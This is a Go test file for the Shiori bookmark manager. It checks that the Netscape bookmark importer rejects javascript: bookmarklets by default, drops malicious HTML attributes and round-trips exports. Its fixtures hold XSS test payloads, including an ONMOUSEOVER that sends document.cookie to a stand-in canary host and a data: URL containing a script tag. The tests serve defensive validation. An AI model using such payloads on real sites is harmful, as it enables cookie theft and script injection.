package cmd

import (
	"context"
	"path/filepath"
	"strings"
	"testing"

	"github.com/go-shiori/shiori/internal/database"
	"github.com/go-shiori/shiori/internal/model"
	"github.com/stretchr/testify/require"
)

// acceptanceBookmarkletFixture is a Netscape Bookmark file containing exactly the three
// kinds of entries called out in the acceptance scenario:
//
//  1. one ordinary http(s) link (with UTM parameters that must still be
//     cleaned exactly as before),
//  2. one legitimate javascript: bookmarklet whose script contains quotes
//     (entity-encoded in the source file, as real browsers export them),
//  3. one anchor carrying malicious HTML event-handler attributes
//     (onclick/onmouseover with a canary request). The importer only reads
//     href/tags/dates/text, so those attributes must never reach the stored
//     bookmark.
const acceptanceBookmarkletFixture = `<!DOCTYPE NETSCAPE-Bookmark-file-1>
<META HTTP-EQUIV="Content-Type" CONTENT="text/html; charset=UTF-8">
<TITLE>Bookmarks</TITLE>
<H1>Bookmarks</H1>
<DL><p>
	<DT><H3>Toolbar</H3>
	<DL><p>
		<DT><A HREF="https://example.com/normal?utm_source=test&amp;q=one" ADD_DATE="1700000000" LAST_MODIFIED="1700000000" TAGS="normal,work">Normal Link</A>
		<DT><A HREF="javascript:(function(){alert(&quot;bookmarklet&quot;)})();" ADD_DATE="1700000001" LAST_MODIFIED="1700000001" TAGS="tool">My Bookmarklet</A>
		<DT><A HREF="javascript:alert(1)" ADD_DATE="1700000002" LAST_MODIFIED="1700000002" TAGS="evil" ONCLICK="alert('xss')" ONMOUSEOVER="fetch('http://canary.example/steal?c='+document.cookie)">Malicious HTML Attribute</A>
	</DL><p>
</DL><p>
`

func newBookmarkletFixtureDB(t *testing.T) model.DB {
	t.Helper()
	ctx := context.Background()
	db, err := database.OpenSQLiteDatabase(ctx, filepath.Join(t.TempDir(), "shiori.db"))
	require.NoError(t, err)
	require.NoError(t, db.Migrate(ctx))
	return db
}

func bookmarkletURLsOf(books []model.BookmarkDTO) []string {
	urls := make([]string, 0, len(books))
	for _, b := range books {
		urls = append(urls, b.URL)
	}
	return urls
}

func TestParseNetscapeBookmarks_DefaultRejectsBookmarklets(t *testing.T) {
	db := newBookmarkletFixtureDB(t)

	books, err := parseNetscapeBookmarks(context.Background(), db, strings.NewReader(acceptanceBookmarkletFixture), false, false)
	require.NoError(t, err)

	// Only the ordinary https link is imported when the opt-in is off.
	require.Len(t, books, 1)
	require.Equal(t, "https://example.com/normal?q=one", books[0].URL)
	require.Equal(t, "Normal Link", books[0].Title)
}

func TestParseNetscapeBookmarks_ExplicitOptIn(t *testing.T) {
	db := newBookmarkletFixtureDB(t)

	books, err := parseNetscapeBookmarks(context.Background(), db, strings.NewReader(acceptanceBookmarkletFixture), false, true)
	require.NoError(t, err)

	// All three <DT><A> rows produce a bookmark: the normal link plus the
	// two javascript: entries. The malicious event-handler attributes are
	// not part of the parsed DTO and therefore cannot be persisted.
	require.Len(t, books, 3)
	require.Equal(t, []string{
		"https://example.com/normal?q=one",
		`javascript:(function(){alert("bookmarklet")})();`,
		"javascript:alert(1)",
	}, bookmarkletURLsOf(books))

	// Tags are parsed from the TAGS attribute only.
	require.Equal(t, []string{"normal", "work"}, bookmarkletTestTagNames(books[0].Tags))
	require.Equal(t, []string{"tool"}, bookmarkletTestTagNames(books[1].Tags))
	require.Equal(t, []string{"evil"}, bookmarkletTestTagNames(books[2].Tags))

	// The malicious attribute values must not leak into any field.
	for _, b := range books {
		require.NotContains(t, b.URL, "onmouseover")
		require.NotContains(t, b.URL, "canary.example")
		require.NotContains(t, b.Title, "onclick")
	}
}

func TestParseNetscapeBookmarks_MaliciousAttributeOnNormalLink(t *testing.T) {
	fixture := `<!DOCTYPE NETSCAPE-Bookmark-file-1><DL>
<DT><A HREF="https://example.com/safe" ONCLICK="alert(1)" ONERROR="fetch('http://canary.example/')" TAGS="x">Safe link with evil attributes</A>
<DT><A HREF="javascript:" TAGS="bad">Empty bookmarklet</A>
<DT><A HREF="data:text/html,<script>alert(1)</script>">Data URL</A>
</DL>`

	db := newBookmarkletFixtureDB(t)

	// With the opt-in enabled, only the well-formed normal link is accepted;
	// the empty javascript: payload and the data: URL are skipped.
	books, err := parseNetscapeBookmarks(context.Background(), db, strings.NewReader(fixture), false, true)
	require.NoError(t, err)
	require.Len(t, books, 1)
	require.Equal(t, "https://example.com/safe", books[0].URL)
	require.Equal(t, "Safe link with evil attributes", books[0].Title)
}

func TestNetscapeExportRoundTrip_PreservesBookmarkletVerbatim(t *testing.T) {
	db := newBookmarkletFixtureDB(t)
	ctx := context.Background()

	// Import the scenario through the same parser the CLI uses.
	imported, err := parseNetscapeBookmarks(ctx, db, strings.NewReader(acceptanceBookmarkletFixture), false, true)
	require.NoError(t, err)

	saved, err := db.SaveBookmarks(ctx, true, imported...)
	require.NoError(t, err)
	require.Len(t, saved, 3)

	// Export exactly like `shiori export` does.
	var exported strings.Builder
	require.NoError(t, writeNetscapeExport(&exported, saved))
	exportedHTML := exported.String()

	// The exported document must escape the quotes inside the bookmarklet so
	// the HREF attribute stays well-formed.
	require.Contains(t, exportedHTML, `HREF="javascript:(function(){alert(&#34;bookmarklet&#34;)})();"`)
	// Imported event-handler attributes were never stored, so they cannot be
	// resurrected by the exporter.
	require.NotContains(t, exportedHTML, "onclick")
	require.NotContains(t, exportedHTML, "onmouseover")
	require.NotContains(t, exportedHTML, "canary.example")

	// Re-import the exported file into a fresh database and compare the URLs
	// (and titles/tags) with the originally imported set: lossless round trip.
	db2 := newBookmarkletFixtureDB(t)
	reimported, err := parseNetscapeBookmarks(ctx, db2, strings.NewReader(exportedHTML), false, true)
	require.NoError(t, err)
	require.Len(t, reimported, len(saved))
	require.Equal(t, bookmarkletURLsOf(saved), bookmarkletURLsOf(reimported))

	for i := range saved {
		require.Equal(t, saved[i].Title, reimported[i].Title)
		require.Equal(t, bookmarkletTestTagNames(saved[i].Tags), bookmarkletTestTagNames(reimported[i].Tags))
	}

	// The default import of the same exported file still skips bookmarklets.
	db3 := newBookmarkletFixtureDB(t)
	defaultReimport, err := parseNetscapeBookmarks(ctx, db3, strings.NewReader(exportedHTML), false, false)
	require.NoError(t, err)
	require.Len(t, defaultReimport, 1)
	require.Equal(t, "https://example.com/normal?q=one", defaultReimport[0].URL)
}

func bookmarkletTestTagNames(tags []model.TagDTO) []string {
	names := make([]string, 0, len(tags))
	for _, tag := range tags {
		names = append(names, tag.Name)
	}
	return names
}
